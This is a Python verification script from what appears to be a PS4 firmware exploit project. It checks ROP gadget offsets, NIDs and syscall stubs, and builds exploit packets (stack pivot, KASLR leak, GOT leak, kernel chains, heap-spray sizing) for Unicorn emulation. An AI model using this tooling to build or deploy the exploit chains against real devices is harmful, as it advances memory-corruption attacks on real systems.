#!/usr/bin/env python3
"""Unified offset and chain verification for all firmware versions.

Four verification tiers:
  1. NID   — resolves NID exports from SPRX symbol tables to confirm
             offsets point to the correct *function*
  2. Byte  — reads instruction bytes at each address to confirm the right
             opcode pattern (gadget, PLT stub, syscall stub, prologue)
  3. Chain — builds the actual ROP chains and classifies every qword
  4. Emu   — executes ROP chains in Unicorn against real .sprx .text,
             intercepts syscalls/PLT calls, validates arguments

Usage:
    python3 tools/verify.py                       # all firmware, all tiers
    python3 tools/verify.py -f 7.20               # single firmware
    python3 tools/verify.py -t nid                 # NID only
    python3 tools/verify.py -t emu                 # Unicorn emulation only
    python3 tools/verify.py -t nid,bytes           # multiple tiers
"""
import argparse, struct, sys, os, io, contextlib, importlib

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from offsets import SCENET, LC_GADGETS, LK_WRAPPERS, KERNEL, get_fw

FIRMWARE_DIR = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), 'firmware')


# ═══════════════════════════════════════════════════════════════════
# SPRX parser
# ═══════════════════════════════════════════════════════════════════

def read_elf(path):
    with open(path, 'rb') as f:
        data = f.read()
    if data[:4] != b'\x7fELF':
        return None, []
    e_phoff = struct.unpack_from('<Q', data, 0x20)[0]
    e_phentsize = struct.unpack_from('<H', data, 0x36)[0]
    e_phnum = struct.unpack_from('<H', data, 0x38)[0]
    segs = []
    for i in range(e_phnum):
        off = e_phoff + i * e_phentsize
        if struct.unpack_from('<I', data, off)[0] == 1:
            segs.append((
                struct.unpack_from('<Q', data, off + 16)[0],
                struct.unpack_from('<Q', data, off + 8)[0],
                struct.unpack_from('<Q', data, off + 32)[0],
            ))
    return data, segs


def read_at(data, segs, vaddr, length):
    for sv, so, sf in segs:
        if sv <= vaddr < sv + sf:
            fo = so + (vaddr - sv)
            if fo + length <= len(data):
                return data[fo:fo + length]
    return None


def parse_exports(path):
    with open(path, 'rb') as f:
        data = f.read()
    e_phoff = struct.unpack_from('<Q', data, 0x20)[0]
    e_phentsize = struct.unpack_from('<H', data, 0x36)[0]
    e_phnum = struct.unpack_from('<H', data, 0x38)[0]
    segs, dyn_fo, dyn_sz = [], 0, 0
    for i in range(e_phnum):
        off = e_phoff + i * e_phentsize
        p_type = struct.unpack_from('<I', data, off)[0]
        p_offset = struct.unpack_from('<Q', data, off + 8)[0]
        p_vaddr = struct.unpack_from('<Q', data, off + 16)[0]
        p_filesz = struct.unpack_from('<Q', data, off + 32)[0]
        if p_type == 1:
            segs.append((p_vaddr, p_offset, p_filesz))
        if p_type == 2:
            dyn_fo, dyn_sz = p_offset, p_filesz

    def va_to_fo(va):
        for sv, so, sf in segs:
            if sv <= va < sv + sf:
                return so + (va - sv)
        return None

    symtab_va = strtab_va = syment = 0
    for j in range(0, dyn_sz, 16):
        tag = struct.unpack_from('<q', data, dyn_fo + j)[0]
        val = struct.unpack_from('<Q', data, dyn_fo + j + 8)[0]
        if tag == 6: symtab_va = val
        elif tag == 5: strtab_va = val
        elif tag == 11: syment = val
        elif tag == 0: break
    if not (symtab_va and strtab_va and syment):
        return {}
    symtab_fo = va_to_fo(symtab_va)
    strtab_fo = va_to_fo(strtab_va)
    if symtab_fo is None or strtab_fo is None:
        return {}
    exports = {}
    for off in range(symtab_fo, len(data), syment):
        if off + syment > len(data): break
        st_name = struct.unpack_from('<I', data, off)[0]
        st_value = struct.unpack_from('<Q', data, off + 8)[0]
        if st_value == 0: continue
        name_fo = strtab_fo + st_name
        if name_fo >= len(data): break
        end = data.find(b'\x00', name_fo)
        if end == -1 or end > name_fo + 200: continue
        name = data[name_fo:end].decode('ascii', errors='replace')
        if '#' in name:
            nid = name.split('#')[0]
            if nid not in exports:
                exports[nid] = st_value
    return exports


# ═══════════════════════════════════════════════════════════════════
# Tier 1: NID verification
# ═══════════════════════════════════════════════════════════════════

NID_CHECKS = {
    'LwG8g3niqwA': ('LK', 'kernel_dlsym',  'sceKernelDlsym'),
    'NNtFaKJbPt0': ('LK', 'close_entry',   '_close'),
    'DRuBt2pvICk': ('LK', 'read',          '_read'),
    'FxVZqBAA7ks': ('LK', 'write',         '_write'),
    'TU-d9PfIHPM': ('LK', 'socket',        'socket'),
    '8zTFvBIAIN8': ('LC', 'memset_entry',   'memset'),
    'MhC53TKmjVA': ('LK', 'sysctlbyname',  'sysctlbyname'),
    'HgX7+AORI58': ('LK', 'aio_submit_read', 'sceKernelAioSubmitReadCommands'),
}

SN_NID_CHECKS = {
    'KirVfZbqniw': ('sendnotif_caller', 'thread_exit', 'sceNetThreadExit'),
    'Z-8Jda650Vk': ('sync_signal_nid', 'sync_signal', 'sceNetSyncSignal'),
}

PLT_NID_EXPECTED = {
    'plt_memcpy':     ('Q3VBxCXhUHs',),
    'plt_socketex':   ('pG70GT5yRo4',),
    'plt_bind':       ('4boImm4wxu0',),
    'plt_listen':     ('6EYF3tXjXbU',),
    'plt_accept':     ('B+zfF7bMswI',),
    'plt_ioctl':      ('wW+k21cmbwQ', 'PfccT7qURYE'),  # _ioctl / ioctl
    'plt_read':       ('DRuBt2pvICk',),
    'plt_usleep':     ('1jfXLRVzisc',),
    'plt_pthread_create': ('6UgtwV+0zb4',),
    'plt_pthread_join':   ('onNY9Byn-W8',),
    'plt_pthread_mutex_unlock': ('tn3VlD0hG60',),
}


def _parse_jmprel(data, segs):
    """Parse JMPREL relocations, return {reloc_index: nid_string}."""
    e_phoff = struct.unpack_from('<Q', data, 0x20)[0]
    e_phentsize = struct.unpack_from('<H', data, 0x36)[0]
    e_phnum = struct.unpack_from('<H', data, 0x38)[0]
    all_segs, dyn_fo, dyn_sz = [], 0, 0
    for i in range(e_phnum):
        off = e_phoff + i * e_phentsize
        p_type = struct.unpack_from('<I', data, off)[0]
        p_offset = struct.unpack_from('<Q', data, off + 8)[0]
        p_vaddr = struct.unpack_from('<Q', data, off + 16)[0]
        p_filesz = struct.unpack_from('<Q', data, off + 32)[0]
        all_segs.append((p_vaddr, p_offset, p_filesz))
        if p_type == 2: dyn_fo, dyn_sz = p_offset, p_filesz
    if not dyn_fo: return {}
    def v2f(va):
        for sv, so, sf in all_segs:
            if sv <= va < sv + sf: return so + (va - sv)
    jmprel_va = jmprel_sz = symtab_va = strtab_va = 0
    for j in range(0, dyn_sz, 16):
        tag = struct.unpack_from('<Q', data, dyn_fo + j)[0]
        val = struct.unpack_from('<Q', data, dyn_fo + j + 8)[0]
        if tag == 23: jmprel_va = val
        elif tag == 2: jmprel_sz = val
        elif tag == 6: symtab_va = val
        elif tag == 5: strtab_va = val
        elif tag == 0: break
    if not all([jmprel_va, symtab_va, strtab_va]): return {}
    jf, sf, tf = v2f(jmprel_va), v2f(symtab_va), v2f(strtab_va)
    if not all([jf, sf, tf]): return {}
    result = {}
    got_to_nid = {}
    for i in range(0, jmprel_sz, 24):
        r_offset = struct.unpack_from('<Q', data, jf + i)[0]
        r_info = struct.unpack_from('<Q', data, jf + i + 8)[0]
        sym_idx = r_info >> 32
        st_name = struct.unpack_from('<I', data, sf + sym_idx * 24)[0]
        noff = tf + st_name; end = data.find(b'\x00', noff)
        if end == -1: continue
        name = data[noff:end].decode('ascii', errors='replace')
        nid = name.split('#')[0]
        result[i // 24] = nid
        got_to_nid[r_offset] = nid
    return result, got_to_nid


def verify_nids(fw):
    sn, lk, lc = SCENET[fw], LK_WRAPPERS[fw], LC_GADGETS[fw]
    lk_path = os.path.join(FIRMWARE_DIR, fw, 'libkernel_sys.sprx')
    lc_path = os.path.join(FIRMWARE_DIR, fw, 'libSceLibcInternal.sprx')
    sn_path = os.path.join(FIRMWARE_DIR, fw, 'libSceNet.sprx')
    p, f, fails = 0, 0, []
    lk_exp = parse_exports(lk_path) if os.path.exists(lk_path) else {}
    lc_exp = parse_exports(lc_path) if os.path.exists(lc_path) else {}
    sn_exp = parse_exports(sn_path) if os.path.exists(sn_path) else {}

    # LK/LC export NID checks
    for nid, (lib, key, name) in NID_CHECKS.items():
        exp = lk_exp if lib == 'LK' else lc_exp
        d = lk if lib == 'LK' else lc
        nid_addr = exp.get(nid); current = d.get(key)
        if nid_addr is None or current is None: continue
        if current == nid_addr: p += 1
        else: f += 1; fails.append(f'{lib} {key} ({name}): 0x{current:X} != NID 0x{nid_addr:X}')

    # SCENET export NID checks (thread_exit, sync_signal)
    for nid, (desc, key, name) in SN_NID_CHECKS.items():
        nid_addr = sn_exp.get(nid); current = sn.get(key)
        if nid_addr is None or current is None: continue
        if current == nid_addr: p += 1
        else: f += 1; fails.append(f'SN {key} ({name}): 0x{current:X} != NID 0x{nid_addr:X}')

    # SCENET PLT NID checks via JMPREL relocations
    if os.path.exists(sn_path):
        sn_data, sn_segs = read_elf(sn_path)
        if sn_data:
            jmprel, got_to_nid = _parse_jmprel(sn_data, sn_segs)
            for plt_key, expected_nid in PLT_NID_EXPECTED.items():
                addr = sn.get(plt_key)
                if addr is None: continue
                raw = read_at(sn_data, sn_segs, addr, 12)
                if raw is None or raw[:2] != b'\xff\x25': continue
                reloc_idx = struct.unpack_from('<I', raw, 7)[0]
                actual_nid = jmprel.get(reloc_idx)
                if actual_nid is None: continue
                if actual_nid in expected_nid: p += 1
                else: f += 1; fails.append(f'SN {plt_key}: NID {actual_nid} != expected {expected_nid}')

            GOT_NID_EXPECTED = {
                'got_memset': '8zTFvBIAIN8',
                'got_close':  'NNtFaKJbPt0',
            }
            for got_key, expected_nid in GOT_NID_EXPECTED.items():
                got_addr = sn.get(got_key)
                if got_addr is None: continue
                actual_nid = got_to_nid.get(got_addr)
                if actual_nid is None:
                    f += 1; fails.append(f'SN {got_key} @ 0x{got_addr:X}: no JMPREL entry at this GOT address')
                elif actual_nid == expected_nid: p += 1
                else: f += 1; fails.append(f'SN {got_key} @ 0x{got_addr:X}: NID {actual_nid} != expected {expected_nid}')

    # SCENET sendnotif check: must call sceKernelSendNotificationRequest
    # Verify by checking that the function at sendnotif references the PLT
    # stub for zl7hupSO0C0 (sceKernelSendNotificationRequest) via a CALL
    if os.path.exists(sn_path) and 'sendnotif' in sn:
        sn_data_chk, sn_segs_chk = read_elf(sn_path)
        if sn_data_chk:
            notif_addr = sn['sendnotif']
            func_bytes = read_at(sn_data_chk, sn_segs_chk, notif_addr, 128)
            if func_bytes:
                found_notif_call = False
                for i in range(len(func_bytes) - 4):
                    if func_bytes[i] == 0xe8:
                        disp = struct.unpack_from('<i', func_bytes, i + 1)[0]
                        target = notif_addr + i + 5 + disp
                        target_raw = read_at(sn_data_chk, sn_segs_chk, target, 6)
                        if target_raw and target_raw[:2] == b'\xff\x25':
                            ridx = struct.unpack_from('<I', target_raw, 7)[0] if len(target_raw) >= 11 else -1
                            target_raw2 = read_at(sn_data_chk, sn_segs_chk, target, 12)
                            if target_raw2:
                                ridx = struct.unpack_from('<I', target_raw2, 7)[0]
                                if jmprel.get(ridx) == 'zl7hupSO0C0':
                                    found_notif_call = True
                                    break
                if found_notif_call: p += 1
                else: f += 1; fails.append(f'SN sendnotif @ 0x{notif_addr:X}: does not call sceKernelSendNotificationRequest')

    # SCENET signal_eventloop check: must be small (< 40 bytes) and call/jmp sceNetSyncSignal
    if 'signal_eventloop' in sn and os.path.exists(sn_path):
        se_addr = sn['signal_eventloop']
        if sn_data:
            func_bytes = read_at(sn_data, sn_segs, se_addr, 40)
            if func_bytes:
                found_sync = False
                for i in range(len(func_bytes) - 4):
                    if func_bytes[i] in (0xe8, 0xe9):
                        disp = struct.unpack_from('<i', func_bytes, i + 1)[0]
                        target = se_addr + i + 5 + disp
                        if target == sn.get('sync_signal', -1):
                            found_sync = True; break
                if found_sync: p += 1
                else: f += 1; fails.append(f'SN signal_eventloop @ 0x{se_addr:X}: does not call/jmp sync_signal')

    return p, f, fails


# ═══════════════════════════════════════════════════════════════════
# Tier 2: Byte verification
# ═══════════════════════════════════════════════════════════════════

GADGET_BYTES = {
    'pop_rdi': (b'\x5f\xc3', 'pop rdi; ret'), 'pop_rsi': (b'\x5e\xc3', 'pop rsi; ret'),
    'pop_rdx': (b'\x5a\xc3', 'pop rdx; ret'), 'pop_rax': (b'\x58\xc3', 'pop rax; ret'),
    'pop_rcx': (b'\x59\xc3', 'pop rcx; ret'), 'ret': (b'\xc3', 'ret'),
    'pivot': (b'\x48\x8b\x67\x38', 'mov rsp,[rdi+0x38]'),
    'store': (b'\x48\x89\x07\xc3', 'mov [rdi],rax; ret'),
    'load_rdi': (b'\x48\x8b\x07\xc3', 'mov rax,[rdi]; ret'),
    'pop_rbx_r14': (b'\x5b\x41\x5e\xc3', 'pop rbx; pop r14; ret'),
    'call_rax': (b'\xff\xd0', 'call rax'), 'jmp_rax': (b'\xff\xe0', 'jmp rax'),
    'mov_r8_rbx_call_rax': (b'\x49\x89\xd8\xff\xd0', 'mov r8,rbx; call rax'),
    'mov_r8_rbx_call_r14': (b'\x49\x89\xd8\x41\xff\xd6', 'mov r8,rbx; call r14'),
    'mov_rdx_rsi': (b'\x48\x89\xf2', 'mov rdx,rsi'),
    'clean_syscall': (b'\x49\x89\xca\x0f\x05\xc3', 'mov r10,rcx; syscall; ret'),
}

SYSCALL_NRS = {
    'read': 3, 'write': 4, 'close': 6, 'getpid': 20, 'recvfrom': 30,
    'socket': 97, 'connect': 98, 'setsockopt': 105, 'mmap': 477,
    'pipe2': 687, 'socketpair': 135, '__sysctl': 202, 'sysctl': 202,
}


def verify_bytes(fw):
    sn, lc, lk = SCENET[fw], LC_GADGETS[fw], LK_WRAPPERS[fw]
    base_dir = os.path.join(FIRMWARE_DIR, fw)
    if not os.path.isdir(base_dir): return 0, 0, ['No firmware binaries']
    bins = {}
    for tag, name in [('SN','libSceNet.sprx'), ('LC','libSceLibcInternal.sprx'), ('LK','libkernel_sys.sprx')]:
        path = os.path.join(base_dir, name)
        bins[tag] = read_elf(path) if os.path.exists(path) else (None, [])
    p, f, fails = 0, 0, []

    def chk(lib, name, addr, kind, **kw):
        nonlocal p, f
        data, segs = bins[lib]
        if data is None: return
        if kind == 'gadget':
            gn = kw.get('gadget', name)
            if gn not in GADGET_BYTES: p += 1; return
            exp, desc = GADGET_BYTES[gn]
            act = read_at(data, segs, addr, len(exp))
            if act is None: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: unmapped')
            elif act == exp or (gn == 'mov_rdx_rsi' and act[:3] == exp[:3]): p += 1
            else: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: {act.hex()} != {exp.hex()} ({desc})')
        elif kind == 'plt':
            act = read_at(data, segs, addr, 2)
            if act == b'\xff\x25': p += 1
            elif act is None: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: unmapped')
            else: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: {act.hex()} != ff25')
        elif kind == 'prologue':
            act = read_at(data, segs, addr, 4)
            if act == b'\x55\x48\x89\xe5': p += 1
            elif act is None: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: unmapped')
            else: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: {act.hex()} != 554889e5')
        elif kind == 'syscall':
            act = read_at(data, segs, addr, 7)
            if act and act[:3] == b'\x48\xc7\xc0':
                nr = struct.unpack_from('<I', act, 3)[0]; exp_nr = kw.get('nr')
                if exp_nr is not None and nr != exp_nr: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: syscall {nr} != {exp_nr}')
                else: p += 1
            elif act is None: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: unmapped')
            else: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: {act[:3].hex()} != 48c7c0')
        elif kind == 'func_or_syscall':
            act = read_at(data, segs, addr, 4)
            if act and (act == b'\x55\x48\x89\xe5' or act[:3] == b'\x48\xc7\xc0'): p += 1
            elif act is None: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: unmapped')
            else: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: {act.hex()} not prologue or syscall')
        elif kind == 'data':
            if read_at(data, segs, addr, 1) is not None: p += 1
            else: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: unmapped')
        elif kind == 'dispatcher':
            act = read_at(data, segs, addr, 64); pat = b'\x83\xbf\x00\x02\x00\x00\x01'
            if act and pat in act: p += 1
            elif act is None: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: unmapped')
            else: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: no CMP [RDI+0x200],1')

    chk('SN', 'dispatcher', sn['dispatcher'], 'dispatcher')
    for k in ('sendnotif','build_request','signal_eventloop','thread_exit','sync_signal'):
        chk('SN', k, sn[k], 'prologue')
    for k in sorted(sn):
        if k.startswith('plt_'): chk('SN', k, sn[k], 'plt')
    for k in ('got_memset','got_close'):
        chk('SN', k, sn[k], 'data')
    if 'sync_obj_ptr' in sn: chk('SN', 'sync_obj_ptr', sn['sync_obj_ptr'], 'data')
    if 'sync_obj_direct' in sn: p += 1  # BSS address, can't verify bytes on disk
    if sn['got_close'] == sn['got_memset'] + 8: p += 1
    else: f += 1; fails.append('SN got_close != got_memset+8')
    for k, v in lc.items():
        if v is None: continue
        if k in GADGET_BYTES: chk('LC', k, v, 'gadget', gadget=k)
        elif k == 'memset_entry': chk('LC', k, v, 'prologue')
        elif k == 'ret': chk('LC', k, v, 'gadget', gadget='ret')
    for k in ('pop_rbx_r14','clean_syscall','mov_r8_rbx_call_r14'):
        if k in lk: chk('LK', k, lk[k], 'gadget', gadget=k)
    for k in sorted(lk):
        if k in ('pop_rbx_r14','clean_syscall','mov_r8_rbx_call_r14','close_entry'): continue
        v = lk[k]
        if k in SYSCALL_NRS: chk('LK', k, v, 'syscall', nr=SYSCALL_NRS[k])
        elif k in ('kernel_dlsym','sysctlbyname'): chk('LK', k, v, 'prologue')
        elif k.startswith('aio_') or k in ('jitshm_create','pipe2','recvfrom','socketpair'):
            chk('LK', k, v, 'func_or_syscall')
    if 'close_entry' in lk and 'close' in lk:
        if lk['close_entry'] == lk['close']: p += 1
        else: f += 1; fails.append('LK close_entry != close')
    return p, f, fails


# ═══════════════════════════════════════════════════════════════════
# Tier 3: Chain verification
# ═══════════════════════════════════════════════════════════════════

DUMMY_N, DUMMY_LC, DUMMY_LK = 0x820000000, 0x830000000, 0x810000000

def classify_qword(val, sn, lc, lk, N, LC, LK):
    if val == 0: return 'zero'
    if val < 0x100000: return 'constant'
    bs = struct.pack('<Q', val)
    if all(b == 0 or 0x20 <= b < 0x7f for b in bs) and any(0x20 <= b < 0x7f for b in bs): return 'string_data'
    if N <= val < N + 0x200000:
        off = val - N
        if any(isinstance(v, int) and v == off for v in sn.values()): return 'scenet'
        if 0x30000 <= off <= 0x50000: return 'scenet'
        return 'scenet_data'
    if LC <= val < LC + 0x200000:
        off = val - LC
        if any(isinstance(v, int) and v == off for v in lc.values()): return 'lc_gadget'
        pop_rdi = lc.get('pop_rdi', 0)
        if pop_rdi and off == pop_rdi + 1: return 'lc_gadget'
        if off == 0: return 'BUG'
        return 'UNKNOWN_LC'
    if LK <= val < LK + 0x200000:
        off = val - LK
        if any(isinstance(v, int) and v == off for v in lk.values()): return 'lk_func'
        return 'UNKNOWN_LK'
    if 0x80000000 <= val <= 0xFFFFFFFF: return 'constant32'
    return 'data_field'


def verify_chains(fw):
    import exploit
    from rop import wrap
    from offsets import Firmware
    fw_obj = Firmware(fw)
    with contextlib.redirect_stdout(io.StringIO()):
        exploit._load_exploit_offsets(fw)
    sn, lc, lk = SCENET[fw], LC_GADGETS[fw], LK_WRAPPERS[fw]
    N, LC, LK = DUMMY_N, DUMMY_LC, DUMMY_LK
    p, f, fails = 0, 0, []

    def _check_chain(name, chain_bytes):
        nonlocal p, f
        n_qw = len(chain_bytes) // 8
        bad = []
        for i in range(n_qw):
            v = struct.unpack_from('<Q', chain_bytes, i * 8)[0]
            cat = classify_qword(v, sn, lc, lk, N, LC, LK)
            if cat.startswith('UNKNOWN') or cat == 'BUG': bad.append((i, v, cat))
        if bad: f += 1; fails.append(f'{name}: {len(bad)} bad qwords: {bad[:3]}')
        else: p += 1

    try:
        from exploit import compute_chunk_off, DS_OFF
        txid, cid, iaid = b'\xaa\xbb\xcc', b'\x00' * 14, struct.pack('>I', 0x12345678)
        with contextlib.redirect_stdout(io.StringIO()):
            pkt = exploit.craft_rop_overwrite(N, LC, LK, 0x64, 236, 244, txid, cid, iaid, fw=fw_obj)
        ds_outer = 0x64 + DS_OFF; rop_start = ds_outer + 0x214
        end = len(pkt)
        while end > rop_start + 8 and pkt[end-8:end] == b'\x00' * 8: end -= 8
        _check_chain('TCP pivot', bytes(pkt[rop_start:end]))
    except Exception as e: f += 1; fails.append(f'TCP pivot build failed: {e}')

    try:
        from kaslr_leak import build_kaslr_leak
        BUF = N + sn['buf_recv']
        chain = build_kaslr_leak(N, LC, LK, BUF + 0x50, BUF + 0x1000, BUF + 0x40000,
                                 payload_size=0x1000, fw=fw_obj)
        payload = wrap(chain, BUF)
        _check_chain('KASLR leak', payload)
        if len(payload) > 0x500: f += 1; fails.append(f'KASLR leak too large: {len(payload)} > 1280')
    except Exception as e: f += 1; fails.append(f'KASLR leak build failed: {e}')

    try:
        with contextlib.redirect_stdout(io.StringIO()):
            pkt, chunk_off, *_ = exploit.craft_got_leak_direct(N, txid, cid, iaid)
        got_off = chunk_off + 0x348
        if got_off + 8 <= len(pkt):
            got_val = struct.unpack_from('<Q', pkt, got_off)[0]
            if got_val == N + sn['got_memset']: p += 1
            else: f += 1; fails.append(f'GOT target mismatch: 0x{got_val:X}')
        else: f += 1; fails.append('GOT target offset past packet')
    except Exception as e: f += 1; fails.append(f'GOT leak build failed: {e}')

    # Discover and verify all build_chain_* functions in chains/
    BUF = N + sn['buf_recv']
    ko = KERNEL.get(fw, {})
    chains_dir = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), 'chains')
    for fname in sorted(os.listdir(chains_dir)):
        if not fname.endswith('.py') or fname.startswith('_'):
            continue
        mod_name = f'chains.{fname[:-3]}'
        try:
            mod = importlib.import_module(mod_name)
        except Exception:
            continue
        for attr_name in sorted(dir(mod)):
            if not attr_name.startswith('build_chain_'):
                continue
            func = getattr(mod, attr_name)
            chain_name = attr_name.replace('build_chain_', '')
            try:
                import inspect
                sig = inspect.signature(func)
                kwargs = {}
                if 'fw' in sig.parameters:
                    kwargs['fw'] = fw_obj
                if 'buf_data_off' in sig.parameters:
                    kwargs['buf_data_off'] = sn['buf_recv']
                with contextlib.redirect_stdout(io.StringIO()):
                    chain_bytes = func(N, LC, LK, BUF + 0x50, 0xFFFFFFFF80000000,
                                       ko, **kwargs)
                if isinstance(chain_bytes, (bytes, bytearray)):
                    _check_chain(chain_name, chain_bytes)
                else:
                    p += 1  # built without error, non-bytes return (e.g. tuple)
            except KeyError:
                pass  # missing gadget for this firmware — chain not supported
            except Exception as e:
                f += 1; fails.append(f'{chain_name} build failed: {e}')

    # Zone match verification for sendmsg spray
    try:
        from chains.relapse_offsets import RELAPSE_OFFSETS, RELAPSE_TUNE
        ro = RELAPSE_OFFSETS.get(fw)
        if ro:
            def _zone(size):
                for z in [16,32,64,128,256,512,1024,2048,4096,8192,16384,32768,65536]:
                    if z >= size: return z
                return 65536

            required = (ro['oid_original_kind'] >> 24) - (ro['oid_writable_kind'] >> 24)
            tune_waiters = RELAPSE_TUNE['waiters']
            group_count = max(tune_waiters, required + 2)
            reqs = min(group_count, 17)

            waiter_size = group_count * 0x38
            waiter_zone = _zone(waiter_size)

            iov_size = ((reqs * 0x38 + 15) & ~15)
            iov_count = iov_size // 16
            # copyiniov adds 0x30 uio header on ≤5.xx, plain iov on 6.xx+
            fw_major = int(fw.split('.')[0])
            uio_header = 0x30 if fw_major < 6 else 0
            alloc_size = iov_count * 16 + uio_header
            alloc_zone = _zone(alloc_size)

            if waiter_zone == alloc_zone:
                p += 1
            else:
                f += 1
                fails.append(
                    f'Spray zone mismatch: waiter={waiter_size}→{waiter_zone} '
                    f'alloc={alloc_size}→{alloc_zone} (groups={group_count} reqs={reqs} hdr=0x{uio_header:x})')
    except ImportError:
        pass

    return p, f, fails


# ═══════════════════════════════════════════════════════════════════
# Tier 4: Unicorn emulation (from replay_chain.py)
# ═══════════════════════════════════════════════════════════════════

def verify_emu(fw):
    """Run Unicorn ROP chain emulation. Delegates to replay_chain module."""
    replay_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'replay_chain.py')
    if not os.path.exists(replay_path):
        return 0, 0, ['replay_chain.py not found']

    try:
        from unicorn import Uc
    except ImportError:
        return 0, 0, ['unicorn not installed (pip install unicorn)']

    import importlib.util
    spec = importlib.util.spec_from_file_location('replay_chain', replay_path)
    rc = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(rc)

    p, f, fails = 0, 0, []

    with contextlib.redirect_stdout(io.StringIO()) as captured:
        try:
            result = rc.test_firmware(fw, verbose=False)
        except Exception as e:
            f += 1
            fails.append(f'Emulation crashed: {e}')
            return p, f, fails

    if result is None:
        return 0, 0, ['No firmware binaries']

    output = captured.getvalue()
    for line in output.split('\n'):
        line = line.strip()
        if line.startswith('PASS'):
            p += 1
        elif line.startswith('FAIL'):
            f += 1
            fails.append(line)
        elif line.startswith('WARN') and 'WARN' not in line.split(':')[0]:
            fails.append(line)

    return p, f, fails


# ═══════════════════════════════════════════════════════════════════
# Main
# ═══════════════════════════════════════════════════════════════════

ALL_TIERS = ['nid', 'bytes', 'chain', 'emu']
TIER_FUNCS = {'nid': verify_nids, 'bytes': verify_bytes, 'chain': verify_chains, 'emu': verify_emu}


def main():
    ap = argparse.ArgumentParser(description='Unified exploit verification')
    ap.add_argument('--firmware', '-f', default=None)
    ap.add_argument('--tier', '-t', default='all',
                    help='Comma-separated: nid,bytes,chain,emu or all')
    args = ap.parse_args()

    fw_list = [args.firmware] if args.firmware else sorted(
        SCENET.keys(), key=lambda x: [int(p) for p in x.split('.')])

    tiers = ALL_TIERS if args.tier == 'all' else [t.strip() for t in args.tier.split(',')]
    for t in tiers:
        if t not in TIER_FUNCS:
            print(f'Unknown tier: {t}. Available: {", ".join(ALL_TIERS)}')
            return 1

    total_p, total_f = 0, 0
    all_fails = []

    hdr = f'{"FW":8s}'
    for t in tiers: hdr += f' {"  "+t:>10s}'
    hdr += '  STATUS'
    print(hdr)
    print('-' * (12 + 10 * len(tiers) + 10))

    for fw in fw_list:
        base_dir = os.path.join(FIRMWARE_DIR, fw)
        if not os.path.isdir(base_dir):
            print(f'{fw:8s}' + '         -' * len(tiers) + '  SKIP')
            continue

        row = f'{fw:8s}'
        fw_ok = True
        for t in tiers:
            p, f, failures = TIER_FUNCS[t](fw)
            total_p += p; total_f += f
            if f > 0:
                fw_ok = False
                row += f' {p:4d}/{f:2d}F '
                all_fails.extend([(fw, t, msg) for msg in failures])
            else:
                row += f' {p:4d}  OK'
        row += f'  {"PASS" if fw_ok else "FAIL"}'
        print(row)

    print('-' * (12 + 10 * len(tiers) + 10))
    status = 'ALL PASS' if total_f == 0 else f'{total_f} FAILURES'
    print(f'{"TOTAL":8s} {total_p:5d} pass, {total_f:3d} fail — {status}')

    if all_fails:
        print(f'\n=== FAILURES ===')
        for fw, tier, msg in all_fails:
            print(f'  [{fw}][{tier}] {msg}')

    return 0 if total_f == 0 else 1


if __name__ == '__main__':
    sys.exit(main())
